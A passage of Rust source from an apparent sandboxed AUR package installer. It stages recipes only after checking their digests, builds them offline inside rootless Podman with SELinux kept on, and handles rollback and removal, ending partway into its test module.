/// verifies exact raw-byte SHA-256 digests AND negative presence guards against `verified_fp`.
/// Unlisted `$startdir` helper files are NEVER copied into Stage 2!
fn stage_verified_arch_oci_recipe(
    snapshot_dir: &Path,
    stage2_recipe: &Path,
    ir: &PackageIr,
    verified_fp: &AuditFingerprint,
) -> Result<()> {
    let snap_meta = fs::symlink_metadata(snapshot_dir)
        .with_context(|| format!("Failed to inspect snapshot dir '{}'", snapshot_dir.display()))?;
    if snap_meta.file_type().is_symlink() || !snap_meta.is_dir() {
        bail!(
            "Refusing symlink or non-directory AUR snapshot '{}'",
            snapshot_dir.display()
        );
    }
    fs::create_dir_all(stage2_recipe)?;

    // 1. `PKGBUILD` (positive SHA-256 verification OR negative presence guard)
    let src_pb = snapshot_dir.join("PKGBUILD");
    if !verified_fp.pkgbuild_sha256.is_empty() {
        let dst_pb = stage2_recipe.join("PKGBUILD");
        copy_regular_nofollow(&src_pb, &dst_pb, 512 * 1024, "AUR PKGBUILD")?;
        let staged_pb_sha = sha256_file(&dst_pb)?;
        if staged_pb_sha != verified_fp.pkgbuild_sha256 {
            bail!(
                "SNAPSHOT_TOCTOU_MISMATCH: staged PKGBUILD digest ({staged_pb_sha}) does not match audited digest ({})",
                verified_fp.pkgbuild_sha256
            );
        }
    } else if fs::symlink_metadata(&src_pb).is_ok() {
        bail!(
            "SNAPSHOT_TOCTOU_MISMATCH: unexpected PKGBUILD appeared in snapshot '{}' after audit",
            snapshot_dir.display()
        );
    }

    // 2. `.SRCINFO` (positive SHA-256 verification OR negative presence guard — closes PKGBUILD-only drop-in TOCTOU!)
    let src_si = snapshot_dir.join(".SRCINFO");
    if !verified_fp.srcinfo_sha256.is_empty() {
        let dst_si = stage2_recipe.join(".SRCINFO");
        copy_regular_nofollow(&src_si, &dst_si, 512 * 1024, "AUR .SRCINFO")?;
        let staged_si_sha = sha256_file(&dst_si)?;
        if staged_si_sha != verified_fp.srcinfo_sha256 {
            bail!(
                "SNAPSHOT_TOCTOU_MISMATCH: staged .SRCINFO digest ({staged_si_sha}) does not match audited digest ({})",
                verified_fp.srcinfo_sha256
            );
        }
    } else if fs::symlink_metadata(&src_si).is_ok() {
        bail!(
            "SNAPSHOT_TOCTOU_MISMATCH: unexpected .SRCINFO appeared in snapshot '{}' after audit",
            snapshot_dir.display()
        );
    }

    // 3. Declared `.install` hooks (allowlisted + exact raw-byte SHA-256 verification)
    let mut staged_rel_names: HashSet<String> = HashSet::new();
    staged_rel_names.insert("PKGBUILD".to_string());
    staged_rel_names.insert(".SRCINFO".to_string());

    let mut hook_names: Vec<String> = ir.install_scripts.clone();
    if let Some(ref single) = ir.install_script {
        if !hook_names.iter().any(|x| x == single) {
            hook_names.push(single.clone());
        }
    }
    hook_names.sort();
    for rel in &hook_names {
        if rel.is_empty()
            || rel.starts_with('.')
            || rel.contains('/')
            || rel.contains('\\')
            || rel.contains("..")
            || rel.contains('\0')
        {
            bail!("Unsafe .install script filename declared in recipe: '{rel}'");
        }
        let src_hook = snapshot_dir.join(rel);
        match fs::symlink_metadata(&src_hook) {
            Ok(_) => {
                if staged_rel_names.insert(rel.clone()) {
                    copy_regular_nofollow(
                        &src_hook,
                        &stage2_recipe.join(rel),
                        256 * 1024,
                        "AUR .install hook",
                    )?;
                }
            }
            Err(e) if e.kind() == ErrorKind::NotFound => {}
            Err(e) => return Err(e.into()),
        }
    }
    let (_, staged_hooks_sha) = read_and_hash_recipe_install_hooks(stage2_recipe, ir)?;
    if staged_hooks_sha != verified_fp.install_hooks_sha256 {
        bail!(
            "SNAPSHOT_TOCTOU_MISMATCH: staged .install hooks digest ({staged_hooks_sha}) does not match audited digest ({})",
            verified_fp.install_hooks_sha256
        );
    }

    // 4. Declared local `source=()` files ONLY (subsequently checksum-verified in `acquire_verified_oci_sources`)
    for src in &ir.sources {
        let raw_uri = src.uri.as_str();
        if raw_uri.contains("://") {
            continue;
        }
        if raw_uri.is_empty()
            || raw_uri.starts_with('.')
            || raw_uri.contains('/')
            || raw_uri.contains('\\')
            || raw_uri.contains("..")
            || raw_uri.contains('\0')
        {
            bail!("Unsafe local source filename in Arch OCI recipe: '{raw_uri}'");
        }
        if staged_rel_names.insert(raw_uri.to_string()) {
            copy_regular_nofollow(
                &snapshot_dir.join(raw_uri),
                &stage2_recipe.join(raw_uri),
                MAX_SOURCE_DOWNLOAD_BYTES,
                "AUR local source file",
            )?;
        }
    }

    Ok(())
}

fn install_strategy_b_arch_oci(
    paths: &PortadoraPaths,
    report: &PortabilityReport,
    snapshot_dir: &Path,
    allow_live_ram: bool,
    no_cache: bool,
    _requested_profile: Option<ThreatProfilePreset>,
    quiet_stdout: bool,
    verified_fp: &AuditFingerprint,
) -> Result<PortadoraRecord> {
    let ir = &report.ir;
    let pkg = validate_pkg_name(&ir.pkgname).map_err(|e| anyhow::anyhow!(e))?;
    let ver = ir
        .validate_version_fields()
        .map_err(|e| anyhow::anyhow!(e))?;

    let is_live = SolarConfig::is_live_iso_boot();
    if is_live && !allow_live_ram {
        let mem = read_mem_available_mib();
        if mem < LIVE_ISO_MIN_RAM_MIB_FOR_OCI {
            bail!(
                "Arch OCI sandbox blocked on Live ISO with {mem} MiB available RAM (< {LIVE_ISO_MIN_RAM_MIB_FOR_OCI} MiB) to protect live desktop; pass --allow-live-ram to override"
            );
        }
    }

    let backend = detect_podman_storage_backend(paths);
    if backend == PodmanStorageBackend::Unavailable {
        bail!(
            "OCI_STORAGE_UNAVAILABLE: no SELinux-enforcing rootless Podman storage backend (native overlay, fuse-overlayfs, or bounded Live VFS) is available; Portadora refuses to disable SELinux confinement"
        );
    }
    if backend == PodmanStorageBackend::LiveIsoVfs {
        check_available_disk_space(Path::new("/tmp"), LIVE_ISO_VFS_MIN_TMP_BYTES)
            .context("Live ISO /tmp tmpfs has insufficient free space for bounded VFS OCI build")?;
        eprintln!(
            "Portadora Notice: Live ISO overlayfs detected; using bounded /tmp VFS Podman fallback ({}) with SELinux Enforcing preserved.",
            live_iso_vfs_root().display()
        );
    }

    let oci_base_fqin = resolve_arch_oci_fqin_for_arch(crate::ir::HOST_ARCH)?;

    let sandbox_dir = paths.sandboxes_dir.join(pkg);
    fs::create_dir_all(sandbox_dir.join(".config"))?;
    fs::create_dir_all(sandbox_dir.join(".local/share"))?;
    fs::create_dir_all(sandbox_dir.join(".cache"))?;

    let safe_tag = sanitize_oci_tag(&ver);
    let stage1_tag = format!("localhost/portadora-stage1-{pkg}:{safe_tag}");
    let image_tag = format!("localhost/portadora-{pkg}:{safe_tag}");

    let build_ctx = if backend == PodmanStorageBackend::LiveIsoVfs {
        let base = live_iso_oci_build_base();
        ensure_private_tmp_dir(&base)?;
        base.join(pkg)
    } else {
        paths.cache_dir.join("oci-build").join(pkg)
    };
    if build_ctx.exists() {
        fs::remove_dir_all(&build_ctx)?;
    }
    let stage1_ctx = build_ctx.join("stage1");
    let stage2_ctx = build_ctx.join("stage2");
    let stage2_recipe = stage2_ctx.join("recipe");
    let stage2_sources = stage2_ctx.join("sources");
    fs::create_dir_all(&stage1_ctx)?;
    fs::create_dir_all(&stage2_recipe)?;
    fs::create_dir_all(&stage2_sources)?;

    let mut cleanup = OciTempCleanupGuard {
        build_ctx: build_ctx.clone(),
        stage1_tag: None,
    };

    // Allowlist-stage & cryptographically verify `PKGBUILD`, `.SRCINFO`, declared `.install` hooks,
    // and declared local sources into private `stage2_recipe` (blocks TOCTOU & unlisted `$startdir` files!).
    stage_verified_arch_oci_recipe(snapshot_dir, &stage2_recipe, ir, verified_fp)?;

    // Stage 1 ONLY receives the verified `.SRCINFO` from our private staged copy!
    let staged_srcinfo = stage2_recipe.join(".SRCINFO");
    if !verified_fp.srcinfo_sha256.is_empty() && staged_srcinfo.is_file() {
        copy_regular_nofollow(
            &staged_srcinfo,
            &stage1_ctx.join(".SRCINFO"),
            512 * 1024,
            "verified Stage 1 .SRCINFO",
        )?;
    } else {
        atomic_write(&stage1_ctx.join(".SRCINFO"), b"")?;
    }

    // STAGE 1 (Network Permitted): Acquire & checksum-verify sources on host from verified private copy + build Arch toolchain base (NO PKGBUILD executed!)
    let source_hashes = acquire_verified_oci_sources(ir, &stage2_recipe, &stage2_sources)?;
    let stage1_cf = build_arch_oci_stage1_containerfile_for(&oci_base_fqin, crate::ir::HOST_ARCH);
    atomic_write(&stage1_ctx.join("Containerfile.stage1"), stage1_cf.as_bytes())?;

    let mut s1_cmd = Command::new("/usr/bin/podman");
    configure_podman_command(&mut s1_cmd, backend)?;
    s1_cmd.arg("build");
    s1_cmd.args(arch_oci_build_extra_args(backend));
    if no_cache {
        s1_cmd.arg("--no-cache");
    }
    s1_cmd
        .args(["-t", &stage1_tag, "-f"])
        .arg(stage1_ctx.join("Containerfile.stage1"))
        .arg(&stage1_ctx);
    let s1_status = run_podman_build_step(s1_cmd, quiet_stdout, "Stage 1 toolchain")?;
    if !s1_status.success() {
        bail!(
            "Arch OCI Stage 1 (toolchain/deps) podman build failed for '{pkg}' (storage={}) with status {s1_status}",
            backend.as_str()
        );
    }
    cleanup.stage1_tag = Some((backend, stage1_tag.clone()));

    // STAGE 2 (Network DISABLED by default: `--pull=never --network=none`, read-only sources,
    // cgroup-aware CPU/RAM budget via BuildResourceBudget):
    // Executes `makepkg` completely offline; recipes attempting hidden network downloads inside `build()` fail cleanly.
    let budget = crate::build_intel::BuildResourceBudget::detect(1);
    let comp_cache = crate::build_intel::CompilerCacheStatus::detect(paths, !no_cache);
    let (cache_kind, _cache_helpful) =
        crate::build_intel::CompilerCacheStatus::relevant_for_build_system(ir.build_system);
    let stage2_cf = build_arch_oci_stage2_containerfile_with_budget(
        &stage1_tag,
        budget.parallel_jobs,
        no_cache,
    );
    atomic_write(&stage2_ctx.join("Containerfile.stage2"), stage2_cf.as_bytes())?;

    let mem_arg = format!("{}m", budget.oci_memory_mb);
    let cpus_arg = budget.oci_cpus.to_string();
    let mut s2_cmd = Command::new("/usr/bin/podman");
    configure_podman_command(&mut s2_cmd, backend)?;
    s2_cmd.arg("build");
    s2_cmd.args(arch_oci_build_extra_args(backend));
    if no_cache {
        s2_cmd.arg("--no-cache");
    }
    s2_cmd.args([
        "--pull=never",
        "--network=none",
        "--memory",
        &mem_arg,
        "--cpus",
        &cpus_arg,
        "--pids-limit",
        "256",
        "-t",
        &image_tag,
        "-f",
    ]);
    s2_cmd.arg(stage2_ctx.join("Containerfile.stage2")).arg(&stage2_ctx);
    let s2_status = run_podman_build_step(s2_cmd, quiet_stdout, "Stage 2 offline makepkg")?;
    drop(cleanup);
    let _ = (comp_cache.enabled, cache_kind);

    if !s2_status.success() {
        bail!(
            "OFFLINE_BUILD_FAILED: Arch OCI Stage 2 (--network=none) makepkg build failed for '{pkg}' (storage={}) with status {s2_status}. If this PKGBUILD downloads dependencies during build(), it requires manual review rather than silent build-time network access",
            backend.as_str()
        );
    }

    let exec_cmd = discover_oci_installed_binary_with_backend(&image_tag, pkg, backend)
        .ok_or_else(|| {
            let mut rmi = Command::new("/usr/bin/podman");
            if configure_podman_command(&mut rmi, backend).is_ok() {
                let _ = rmi
                    .args(["rmi", "-f", &image_tag])
                    .stdout(std::process::Stdio::null())
                    .stderr(std::process::Stdio::null())
                    .status();
            }
            anyhow::anyhow!(
                "Arch OCI image built for '{pkg}' did not install any executable under /usr/bin/"
            )
        })?;

    // Record pinned base and built OCI image digests for provenance
    let oci_base_digest = inspect_podman_image_field(backend, &oci_base_fqin, "{{.Digest}}");
    let oci_image_digest = inspect_podman_image_field(backend, &image_tag, "{{.Id}}");

    let manifest_path = sandbox_dir.join("permissions.toml");
    let manifest = AppPermissionManifest::from_preset(pkg, verified_fp.target_profile);
    save_permission_manifest(&manifest_path, &manifest)?;

    let launcher_path = paths.bin_dir.join(format!("portadora-{pkg}"));
    let script = generate_arch_oci_wrapper_script(
        pkg,
        &image_tag,
        &exec_cmd,
        &sandbox_dir,
        &manifest,
        backend,
    )?;
    atomic_write(&launcher_path, script.as_bytes())?;
    fs::set_permissions(&launcher_path, fs::Permissions::from_mode(0o755))?;

    let desktop_path = paths.desktop_dir.join(format!("portadora-{pkg}.desktop"));
    let desktop_body = generate_isolated_desktop_entry(ir, &launcher_path)?;
    atomic_write(&desktop_path, desktop_body.as_bytes())?;

    let previous_version = load_registry(paths)
        .ok()
        .and_then(|reg| reg.packages.get(pkg).map(|r| r.version.clone()))
        .filter(|prev| prev != &ver);

    let mut fp = BuildFingerprint {
        source_commit: ir.aur_git_commit.clone(),
        pkgbuild_sha256: ir.pkgbuild_sha256.clone(),
        srcinfo_sha256: ir.srcinfo_sha256.clone(),
        install_hooks_sha256: ir.install_hooks_sha256.clone(),
        source_checksums: source_hashes.clone(),
        dependency_versions: BTreeMap::new(),
        compiler_version: None,
        toolchain_image_digest: oci_base_digest.clone(),
        build_flags: vec!["stage2:--network=none".to_string()],
        patch_set: Vec::new(),
        target_arch: crate::ir::HOST_ARCH.to_string(),
        optimization_profile: OptimizationProfile::Generic,
        fingerprint_sha256: String::new(),
    };
    fp.recompute_digest();

    let record = PortadoraRecord {
        pkgname: pkg.to_string(),
        pkgbase: ir.pkgbase.clone(),
        version: ver,
        previous_version,
        strategy: InstallStrategy::ArchOciSandbox,
        compatibility_mode: InstallStrategy::ArchOciSandbox.compatibility_mode(),
        threat_profile: manifest.application.profile,
        permissions_manifest_path: Some(manifest_path.display().to_string()),
        install_root: sandbox_dir.display().to_string(),
        current_link: sandbox_dir.display().to_string(),
        data_dir: sandbox_dir.display().to_string(),
        launchers: vec![launcher_path.display().to_string()],
        desktop_files: vec![desktop_path.display().to_string()],
        pkgbuild_sha256: ir.pkgbuild_sha256.clone(),
        srcinfo_sha256: ir.srcinfo_sha256.clone(),
        aur_git_commit: ir.aur_git_commit.clone(),
        source_hashes,
        portability_score: report.score,
        verdict: report.verdict,
        installed_at: Utc::now().to_rfc3339(),
        oci_image: Some(image_tag),
        oci_base_digest,
        oci_image_digest,
        oci_storage_backend: Some(backend.as_str().to_string()),
        live_iso_selinux_exception: false,
        build_fingerprint: Some(fp),
        audit_fingerprint: Some(verified_fp.fingerprint_sha256.clone()),
    };

    let mut reg = load_registry(paths)?;
    reg.packages.insert(pkg.to_string(), record.clone());
    save_registry(paths, &reg)?;
    Ok(record)
}

fn discover_oci_installed_binary_with_backend(
    image_tag: &str,
    pkg: &str,
    backend: PodmanStorageBackend,
) -> Option<String> {
    let mut cmd = Command::new("/usr/bin/podman");
    configure_podman_command(&mut cmd, backend).ok()?;
    cmd.args(["run", "--rm", "--network=none"]);
    let out = cmd
        .args(["--entrypoint", "/usr/bin/pacman", image_tag, "-Qlq", pkg])
        .output()
        .ok()?;
    if !out.status.success() {
        return None;
    }
    let text = String::from_utf8_lossy(&out.stdout);
    let mut bins: Vec<String> = text
        .lines()
        .map(str::trim)
        .filter(|l| l.starts_with("/usr/bin/") && !l.ends_with('/') && l.len() > "/usr/bin/".len())
        .map(ToString::to_string)
        .collect();
    if bins.is_empty() {
        return None;
    }
    let base_cmd = pkg
        .strip_suffix("-bin")
        .or_else(|| pkg.strip_suffix("-git"))
        .or_else(|| pkg.strip_suffix("-appimage"))
        .unwrap_or(pkg);
    bins.sort_by(|a, b| {
        let rank_a = {
            let fname = a.rsplit('/').next().unwrap_or(a.as_str());
            if fname == base_cmd || fname == pkg { 0u8 } else { 1u8 }
        };
        let rank_b = {
            let fname = b.rsplit('/').next().unwrap_or(b.as_str());
            if fname == base_cmd || fname == pkg { 0u8 } else { 1u8 }
        };
        (rank_a, a.as_str()).cmp(&(rank_b, b.as_str()))
    });
    bins.into_iter().next()
}

fn is_confined_direct_child(path: &Path, expected_parent: &Path) -> bool {
    if path.components().any(|c| matches!(c, Component::ParentDir)) {
        return false;
    }
    let Some(parent) = path.parent() else {
        return false;
    };
    let Some(fname) = path.file_name() else {
        return false;
    };
    if fname.is_empty() {
        return false;
    }
    if parent == expected_parent {
        return true;
    }
    match (fs::canonicalize(parent), fs::canonicalize(expected_parent)) {
        (Ok(cp), Ok(ce)) => cp == ce,
        _ => false,
    }
}

/// Atomically rolls back a `NativeIsolated` package's `current` symlink to its recorded `previous_version`
/// (Principle #5: Immutable Versions).
pub fn rollback_installed_package(paths: &PortadoraPaths, pkgname: &str) -> Result<PortadoraRecord> {
    let pkg = validate_pkg_name(pkgname).map_err(|e| anyhow::anyhow!(e))?;
    paths.ensure_dirs()?;
    let _lock = acquire_registry_lock(&paths.lock_path)?;
    let mut reg = load_registry(paths)?;
    let Some(rec) = reg.packages.get_mut(pkg) else {
        bail!("Package '{pkg}' is not installed in Portadora");
    };
    if rec.strategy != InstallStrategy::NativeIsolated {
        bail!("Version symlink rollback is only applicable to NativeIsolated packages");
    }
    let Some(prev_ver) = rec.previous_version.clone() else {
        bail!("Package '{pkg}' has no previous version available for rollback");
    };
    let clean_prev = validate_pkg_version(&prev_ver)
        .map_err(|e| anyhow::anyhow!("Unsafe previous_version in registry: {e}"))?;
    let app_dir = paths.apps_dir.join(pkg);
    let versions_root = app_dir.join("versions");
    let prev_dir = versions_root.join(clean_prev);
    let prev_meta = fs::symlink_metadata(&prev_dir).with_context(|| {
        format!(
            "Previous version directory '{}' no longer exists on disk",
            prev_dir.display()
        )
    })?;
    if prev_meta.file_type().is_symlink() || !prev_meta.is_dir() {
        bail!(
            "Refusing symlink or non-directory rollback target '{}'",
            prev_dir.display()
        );
    }
    let canon_versions = fs::canonicalize(&versions_root)?;
    let canon_prev = fs::canonicalize(&prev_dir)?;
    if !canon_prev.starts_with(&canon_versions) || canon_prev == canon_versions {
        bail!(
            "Rollback target '{}' escaped versions root '{}'",
            canon_prev.display(),
            canon_versions.display()
        );
    }
    let current_link = app_dir.join("current");
    let tmp_link = app_dir.join(".current.rollback.tmp");
    let _ = fs::remove_file(&tmp_link);
    symlink(&prev_dir, &tmp_link)?;
    fs::rename(&tmp_link, &current_link)?;

    let old_cur = rec.version.clone();
    rec.version = clean_prev.to_string();
    rec.previous_version = Some(old_cur);
    rec.install_root = prev_dir.display().to_string();
    let updated = rec.clone();
    save_registry(paths, &reg)?;
    Ok(updated)
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct RemoveOutcome {
    pub removed: bool,
    pub data_purged: bool,
    pub preserved_data_paths: Vec<String>,
}

/// Cleanly removes an installed Portadora package's binaries, launchers, `.desktop` entries, and OCI image.
///
/// Data-safety default:
/// - `purge_data == false`: **PRESERVES** user sandbox configuration/data (`apps/<pkg>/data` and `sandboxes/<pkg>`).
/// - `purge_data == true` (`--purge-data`): also removes user sandbox configuration/data safely.
pub fn remove_installed_package(
    paths: &PortadoraPaths,
    pkgname: &str,
    purge_data: bool,
) -> Result<RemoveOutcome> {
    let pkg = validate_pkg_name(pkgname).map_err(|e| anyhow::anyhow!(e))?;
    paths.ensure_dirs()?;
    let _lock = acquire_registry_lock(&paths.lock_path)?;
    let mut reg = load_registry(paths)?;

    let Some(rec) = reg.packages.remove(pkg) else {
        return Ok(RemoveOutcome {
            removed: false,
            data_purged: false,
            preserved_data_paths: Vec::new(),
        });
    };

    let verify_non_symlink_dir = |p: &Path, label: &str| -> Result<bool> {
        match fs::symlink_metadata(p) {
            Ok(m) => {
                if m.file_type().is_symlink() || !m.is_dir() {
                    bail!(
                        "Refusing symlink or non-directory {label} during remove: {}",
                        p.display()
                    );
                }
                Ok(true)
            }
            Err(e) if e.kind() == ErrorKind::NotFound => Ok(false),
            Err(e) => Err(e).with_context(|| format!("Failed inspecting {label}: {}", p.display())),
        }
    };

    // Perform ALL non-symlink pre-checks BEFORE deleting any launchers or `.desktop` entries so a
    // symlink refusal leaves the registered installation completely intact and atomic.
    let apps_root_exists = verify_non_symlink_dir(&paths.apps_dir, "apps root")?;
    let sb_root_exists = verify_non_symlink_dir(&paths.sandboxes_dir, "sandboxes root")?;

    let app_dir = paths.apps_dir.join(pkg);
    let sb_dir = paths.sandboxes_dir.join(pkg);
    let app_dir_exists = if apps_root_exists {
        verify_non_symlink_dir(&app_dir, "package app directory")?
    } else {
        false
    };
    let sb_dir_exists = if sb_root_exists {
        verify_non_symlink_dir(&sb_dir, "package sandbox directory")?
    } else {
        false
    };

    let mut subdirs_to_remove: Vec<PathBuf> = Vec::new();
    let mut remove_current_link = false;
    let mut remove_perm_file = false;
    let mut native_data_exists = false;
    if !purge_data && app_dir_exists {
        for sub in ["versions", "staging"] {
            let p = app_dir.join(sub);
            if verify_non_symlink_dir(&p, &format!("package '{sub}' subdirectory"))? {
                subdirs_to_remove.push(p);
            }
        }
        let current_link = app_dir.join("current");
        match fs::symlink_metadata(&current_link) {
            Ok(m) if m.file_type().is_symlink() || m.file_type().is_file() => {
                remove_current_link = true;
            }
            Ok(_) => bail!(
                "Refusing unexpected non-file/non-symlink 'current' entry '{}'",
                current_link.display()
            ),
            Err(e) if e.kind() == ErrorKind::NotFound => {}
            Err(e) => return Err(e.into()),
        }
        let perm_file = app_dir.join("permissions.toml");
        match fs::symlink_metadata(&perm_file) {
            Ok(m) if !m.file_type().is_symlink() && m.file_type().is_file() => {
                remove_perm_file = true;
            }
            Ok(_) => bail!(
                "Refusing symlink or non-regular permissions manifest '{}'",
                perm_file.display()
            ),
            Err(e) if e.kind() == ErrorKind::NotFound => {}
            Err(e) => return Err(e.into()),
        }
        native_data_exists =
            verify_non_symlink_dir(&app_dir.join("data"), "package data directory")?;
    }

    for l in &rec.launchers {
        let p = Path::new(l);
        if is_confined_direct_child(p, &paths.bin_dir) {
            if let Err(e) = fs::remove_file(p) {
                if e.kind() != ErrorKind::NotFound {
                    return Err(e).with_context(|| format!("Failed removing launcher '{}'", p.display()));
                }
            }
        }
    }
    for d in &rec.desktop_files {
        let p = Path::new(d);
        if is_confined_direct_child(p, &paths.desktop_dir) {
            if let Err(e) = fs::remove_file(p) {
                if e.kind() != ErrorKind::NotFound {
                    return Err(e).with_context(|| format!("Failed removing desktop file '{}'", p.display()));
                }
            }
        }
    }

    let mut preserved_data_paths = Vec::new();
    if purge_data {
        if app_dir_exists {
            fs::remove_dir_all(&app_dir).with_context(|| {
                format!("Failed purging app directory '{}'", app_dir.display())
            })?;
        }
        if sb_dir_exists {
            fs::remove_dir_all(&sb_dir).with_context(|| {
                format!("Failed purging sandbox directory '{}'", sb_dir.display())
            })?;
        }
    } else {
        // Remove binaries, symlinks, staging, and permissions manifest while preserving user data!
        if app_dir_exists {
            for p in &subdirs_to_remove {
                fs::remove_dir_all(p).with_context(|| {
                    format!("Failed removing package subdirectory '{}'", p.display())
                })?;
            }
            if remove_current_link {
                let current_link = app_dir.join("current");
                fs::remove_file(&current_link).with_context(|| {
                    format!("Failed removing current link '{}'", current_link.display())
                })?;
            }
            if remove_perm_file {
                let perm_file = app_dir.join("permissions.toml");
                fs::remove_file(&perm_file).with_context(|| {
                    format!("Failed removing permissions manifest '{}'", perm_file.display())
                })?;
            }
            if native_data_exists {
                preserved_data_paths.push(app_dir.join("data").display().to_string());
            } else {
                let _ = fs::remove_dir(&app_dir);
            }
        }
        if sb_dir_exists {
            preserved_data_paths.push(sb_dir.display().to_string());
        }
    }

    if let Some(ref img) = rec.oci_image {
        let mut rmi = Command::new("/usr/bin/podman");
        if configure_podman_command(&mut rmi, backend_from_record(&rec)).is_ok() {
            let _ = rmi
                .args(["rmi", "-f", img])
                .stdout(std::process::Stdio::null())
                .stderr(std::process::Stdio::null())
                .status();
        }
    }

    save_registry(paths, &reg)?;
    Ok(RemoveOutcome {
        removed: true,
        data_purged: purge_data,
        preserved_data_paths,
    })
}

/// Static `awk` extractor for `.SRCINFO` Arch package dependencies (used inside `build_arch_oci_stage1_containerfile`
/// and directly verified by unit tests against versioned specs, `_x86_64` keys, and injection strings).
pub(crate) const ARCH_OCI_SRCINFO_AWK_PROGRAM: &str = r#"/^[[:space:]]*(depends|depends_x86_64|makedepends|makedepends_x86_64|checkdepends|checkdepends_x86_64)[[:space:]]*=/{gsub(/^[[:space:]]+|[[:space:]]+$/, "", $2); sub(/[[:space:]]*[<>=:].*/, "", $2); if ($2 ~ /^[a-z0-9@_+][a-z0-9@._+-]*$/) print $2}"#;

pub(crate) const ARCH_OCI_SRCINFO_AWK_PROGRAM_AARCH64: &str = r#"/^[[:space:]]*(depends|depends_aarch64|makedepends|makedepends_aarch64|checkdepends|checkdepends_aarch64)[[:space:]]*=/{gsub(/^[[:space:]]+|[[:space:]]+$/, "", $2); sub(/[[:space:]]*[<>=:].*/, "", $2); if ($2 ~ /^[a-z0-9@_+][a-z0-9@._+-]*$/) print $2}"#;

pub(crate) fn arch_oci_srcinfo_awk_program_for_arch(arch: &str) -> &'static str {
    match arch {
        "aarch64" | "arm64" => ARCH_OCI_SRCINFO_AWK_PROGRAM_AARCH64,
        _ => ARCH_OCI_SRCINFO_AWK_PROGRAM,
    }
}

/// Stage 1 Containerfile (Network Permitted — Toolchain & Static `.SRCINFO` Deps ONLY; ZERO `PKGBUILD` execution).
#[cfg(test)]
pub(crate) fn build_arch_oci_stage1_containerfile() -> String {
    build_arch_oci_stage1_containerfile_for(ARCH_OCI_FQIN, "x86_64")
}

pub(crate) fn build_arch_oci_stage1_containerfile_for(base_fqin: &str, arch: &str) -> String {
    let awk_prog = arch_oci_srcinfo_awk_program_for_arch(arch);
    format!(
        "FROM {base_fqin}\n\
         COPY .SRCINFO /build/.SRCINFO\n\
         RUN pacman -Syu --noconfirm --needed base-devel git \\\n\
          && if [ -s /build/.SRCINFO ]; then \\\n\
               LC_ALL=C awk -F'=' '{awk_prog}' /build/.SRCINFO | LC_ALL=C sort -u | while IFS= read -r dep; do \\\n\
                 pacman -S --noconfirm --needed -- \"$dep\" </dev/null || true; \\\n\
               done; \\\n\
             fi \\\n\
          && useradd -m builder \\\n\
          && rm -f /build/.SRCINFO /var/cache/pacman/pkg/*\n"
    )
}

/// Stage 2 Containerfile (Executed with `--network=none`, `--memory`, `--cpus`, `--pids-limit`!).
/// Mounts/copies Stage 1 host-verified sources read-only (`chmod -R a-w /build/sources`), executes
/// unprivileged `makepkg` completely offline (`SRCDEST=/build/sources`), installs built non-debug
/// packages via `pacman -U`, purges build artifacts, and drops to `USER builder`.
#[cfg(test)]
pub(crate) fn build_arch_oci_stage2_containerfile(stage1_tag: &str) -> String {
    build_arch_oci_stage2_containerfile_with_budget(stage1_tag, 2, false)
}

pub(crate) fn build_arch_oci_stage2_containerfile_with_budget(
    stage1_tag: &str,
    parallel_jobs: usize,
    no_cache: bool,
) -> String {
    let jobs = parallel_jobs.clamp(1, 16);
    let cache_env = if no_cache {
        "CCACHE_DISABLE=1 SCCACHE_DISABLE=1"
    } else {
        "CCACHE_MAXSIZE=2G SCCACHE_CACHE_SIZE=2G"
    };
    format!(
        "FROM {stage1_tag}\n\
         COPY recipe/ /build/recipe/\n\
         COPY sources/ /build/sources/\n\
         RUN chmod -R a+rX,a-w /build/sources \\\n\
          && git config --system --add safe.directory '*' \\\n\
          && mkdir -p /build/work /build/out \\\n\
          && cp -a /build/recipe/. /build/work/ \\\n\
          && chown -R builder:builder /build/work /build/out \\\n\
          && su - builder -c 'cd /build/work && MAKEFLAGS=-j{jobs} CARGO_BUILD_JOBS={jobs} {cache_env} SRCDEST=/build/sources PKGDEST=/build/out makepkg --noconfirm --nocheck' </dev/null \\\n\
          && find /build/out -maxdepth 1 -type f -name '*.pkg.tar*' ! -name '*.sig' ! -name '*-debug-*' | grep -q . \\\n\
          && find /build/out -maxdepth 1 -type f -name '*.pkg.tar*' ! -name '*.sig' ! -name '*-debug-*' -exec pacman -U --noconfirm --noscriptlet -- {{}} + </dev/null \\\n\
          && chmod -R u+w /build/sources \\\n\
          && rm -rf /build/recipe /build/sources /build/work /build/out /var/cache/pacman/pkg/* /home/builder/.cache\n\
         USER builder\n"
    )
}

/// Returns extra `podman build` flags for a storage backend.
/// Strictly preserves SELinux Enforcing across ALL backends — NEVER emits `--security-opt label=disable`!
pub(crate) fn arch_oci_build_extra_args(backend: PodmanStorageBackend) -> &'static [&'static str] {
    match backend {
        PodmanStorageBackend::LiveIsoVfs => &["--layers=false"],
        PodmanStorageBackend::NativeOverlay
        | PodmanStorageBackend::FuseOverlayFs
        | PodmanStorageBackend::Unavailable => &[],
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::deps::resolve_package_dependencies;
    use crate::parser::parse_aur_recipe;
    use crate::security::{evaluate_portability, run_security_audit};
    use solar_common::sha256::sha256_bytes;

    fn make_local_demo_recipe(snap: &Path, ver: &str, payload: &[u8]) -> PortabilityReport {
        fs::create_dir_all(snap).unwrap();
        fs::write(snap.join("demo-tool"), payload).unwrap();
        let digest = sha256_bytes(payload);
        let si = format!(
            "pkgbase = demo-tool-bin\n\tpkgdesc = Isolated demo tool\n\tpkgver = {ver}\n\tpkgrel = 1\n\turl = https://example.org/demo\n\tarch = x86_64\n\tarch = aarch64\n\tlicense = MIT\n\tsource = demo-tool\n\tsha256sums = {digest}\n\npkgname = demo-tool-bin\n"
        );
        let pb = format!(
            "pkgname=demo-tool-bin\npkgver={ver}\npkgrel=1\npkgdesc='Isolated demo tool'\narch=('x86_64' 'aarch64')\nlicense=('MIT')\nsource=('demo-tool')\nsha256sums=('{digest}')\npackage() {{\n  install -Dm755 demo-tool \"$pkgdir/usr/bin/demo-tool\"\n}}\n"
        );
        let ir = parse_aur_recipe(Some(&si), Some(&pb)).unwrap();
        let deps = resolve_package_dependencies(&ir, false);
        let audit = run_security_audit(&ir, Some(&pb), None);
        evaluate_portability(&ir, audit, deps, vec![])
    }

    #[test]
    fn native_strategy_a_local_snapshot_install_permissions_update_rollback_and_remove() {
        let tmp = tempfile::TempDir::new().unwrap();
        let paths = PortadoraPaths::from_roots(
            tmp.path().join("portadora"),
